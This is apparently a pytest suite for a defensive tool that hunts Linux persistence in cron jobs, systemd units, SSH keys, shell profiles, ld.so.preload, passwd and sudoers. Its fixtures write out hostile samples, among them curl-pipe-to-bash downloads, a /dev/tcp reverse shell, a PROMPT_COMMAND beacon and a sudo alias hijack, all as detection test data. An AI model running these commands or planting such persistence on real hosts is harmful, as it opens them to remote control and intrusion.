import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import pytest

from persist_hunter import checks, collector, report, scoring
from persist_hunter.cli import main
from persist_hunter.config import load_config

SAMPLES = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "samples", "hosts")
CFG = load_config()


def art(kind, path, text, user=""):
    return collector.Artifact(host="t", kind=kind, path=path, content=text, user=user, lines=text.splitlines())


def rules(findings):
    return {f.rule for f in findings}


def test_config_loads():
    assert "command_patterns" in CFG and CFG["severity_weights"]["CRITICAL"] > CFG["severity_weights"]["LOW"]


def test_cron_pipe_to_shell():
    a = art("cron", "/etc/cron.d/x", "*/5 * * * * root curl -s http://203.0.113.9/a.sh | bash\n")
    f = checks.check_cron(a, CFG)
    assert "CMD-PIPE-SHELL" in rules(f)
    assert "203.0.113.9" in f[0].indicators


def test_cron_env_lines_and_comments_ignored():
    a = art("cron", "/etc/crontab", "# comment\nSHELL=/bin/sh\nPATH=/usr/bin:/tmp/x\n17 * * * * root run-parts /etc/cron.hourly\n")
    assert checks.check_cron(a, CFG) == []


def test_reverse_shell_is_critical():
    a = art("cron", "/var/spool/cron/crontabs/u", "* * * * * bash -i >& /dev/tcp/198.51.100.5/4444 0>&1\n")
    f = checks.check_cron(a, CFG)
    assert any(x.rule == "CMD-REVSHELL" and x.severity == "CRITICAL" for x in f)


def test_systemd_tmp_exec_and_unknown_unit():
    a = art("systemd", "/etc/systemd/system/evil.service", "[Service]\nExecStart=/tmp/.x/run\n")
    r = rules(checks.check_systemd(a, CFG))
    assert "CMD-TMP-EXEC" in r and "SYS-UNKNOWN-UNIT" in r


def test_systemd_known_unit_clean():
    a = art("systemd", "/etc/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n")
    assert checks.check_systemd(a, CFG) == []


def test_systemd_user_unit():
    a = art("systemd", "/home/bob/.config/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/true\n")
    assert "SYS-USER-UNIT" in rules(checks.check_systemd(a, CFG))


def test_ssh_unknown_root_key_and_forced_command():
    key = 'command="/bin/sh",no-pty ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDabcdefgh evil@box\n'
    f = checks.check_ssh_keys(art("ssh_keys", "/root/.ssh/authorized_keys", key, user="root"), CFG)
    assert {"KEY-FORCED-CMD", "KEY-UNKNOWN"} <= rules(f)
    assert all(x.severity == "HIGH" for x in f)


def test_ssh_allowed_key_is_clean():
    key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIabcdefgh satish.admin@soc-lab\n"
    assert checks.check_ssh_keys(art("ssh_keys", "/home/satish/.ssh/authorized_keys", key, user="satish"), CFG) == []


def test_profile_alias_hijack_and_prompt_command():
    text = "alias sudo='/tmp/s sudo'\nexport PROMPT_COMMAND='curl http://203.0.113.7/x'\n"
    r = rules(checks.check_profile(art("shell_profile", "/home/a/.bashrc", text), CFG))
    assert {"PROF-ALIAS-HIJACK", "PROF-PROMPT-CMD"} <= r


def test_ld_preload_entry_critical():
    f = checks.check_ld_preload(art("ld_preload", "/etc/ld.so.preload", "/usr/lib/libx.so\n"), CFG)
    assert f and f[0].severity == "CRITICAL"


def test_passwd_uid0_and_system_shell():
    text = "root:x:0:0:root:/root:/bin/bash\nsupport:x:0:0::/home/support:/bin/bash\nwww-data:x:33:33::/var/www:/bin/bash\nsync:x:4:65534:sync:/bin:/bin/sync\n"
    r = rules(checks.check_passwd(art("passwd", "/etc/passwd", text), CFG))
    assert "PW-UID0" in r and "PW-SYSTEM-SHELL" in r
    assert len([x for x in checks.check_passwd(art("passwd", "/etc/passwd", text), CFG)]) == 2


def test_sudoers_nopasswd():
    text = "satish ALL=(ALL) NOPASSWD: ALL\nsupport ALL=(ALL) NOPASSWD: ALL\nDefaults env_reset\n"
    f = checks.check_sudoers(art("sudoers", "/etc/sudoers.d/x", text), CFG)
    assert len(f) == 1 and "support" in f[0].title


def test_cluster_needs_two_mechanisms():
    a = checks.check_cron(art("cron", "/etc/cron.d/a", "* * * * * root curl http://203.0.113.9/a | sh\n"), CFG)
    b = checks.check_profile(art("shell_profile", "/root/.bashrc", "curl http://203.0.113.9/b | sh\n"), CFG)
    assert scoring.find_clusters(a) == []
    cl = scoring.find_clusters(a + b)
    assert cl and cl[0]["indicator"] == "203.0.113.9" and len(cl[0]["kinds"]) == 2


def test_score_clean_host_is_zero():
    assert scoring.score_host([], [], CFG) == 0


def test_is_recent():
    assert scoring.is_recent("2026-11-21T02:00:00", "2026-11-01")
    assert not scoring.is_recent("2026-09-01T00:00:00", "2026-11-01")
    assert not scoring.is_recent(None, "2026-11-01")


def test_find_hosts_in_samples():
    names = [n for n, _ in collector.find_hosts(SAMPLES)]
    assert names == ["bastion-01", "db-01", "web-01"]


def test_sample_results():
    arts = collector.collect(SAMPLES)
    findings = checks.run_checks(arts, CFG)
    res = {r["host"]: r for r in scoring.score_all(findings, CFG, ["bastion-01", "db-01", "web-01"])}
    assert res["db-01"]["level"] == "CRITICAL"
    assert any(c["indicator"] == "203.0.113.45" for c in res["web-01"]["clusters"])
    assert "198.51.100.23" in scoring.fleet_indicators(findings)


def test_normal_files_do_not_alert():
    clean = [a for a in collector.collect(SAMPLES) if a.path in ("/etc/crontab", "/etc/cron.daily/logrotate", "/etc/rc.local", "/etc/sudoers")]
    assert clean and checks.run_checks(clean, CFG) == []


def test_reports_have_name_and_valid_json():
    arts = collector.collect(SAMPLES)
    findings = checks.run_checks(arts, CFG)
    res = scoring.score_all(findings, CFG, ["bastion-01", "db-01", "web-01"])
    data = report.build(res, arts, findings)
    assert json.loads(report.to_json(data))["hosts"]
    assert "Satish R (github.com/Satish-R01)" in report.to_html(data)
    assert "| Host |" in report.to_markdown(data)


def test_cli_exit_codes_and_output_dir(tmp_path, capsys):
    assert main(["hunt", SAMPLES, "-o", str(tmp_path)]) == 1
    assert (tmp_path / "report.html").exists() and (tmp_path / "report.json").exists()
    assert main(["hunt", str(tmp_path)]) == 2   # no host folders there


def test_cli_clean_host_exit_zero(tmp_path):
    h = tmp_path / "ok-01" / "etc"
    h.mkdir(parents=True)
    (h / "crontab").write_text("17 * * * * root run-parts /etc/cron.hourly\n")
    assert main(["hunt", str(tmp_path)]) == 0


def test_cli_json_and_min_severity(capsys):
    main(["hunt", SAMPLES, "--json", "--min-severity", "CRITICAL"])
    data = json.loads(capsys.readouterr().out)
    assert all(f["severity"] == "CRITICAL" for h in data["hosts"] for f in h["findings"])
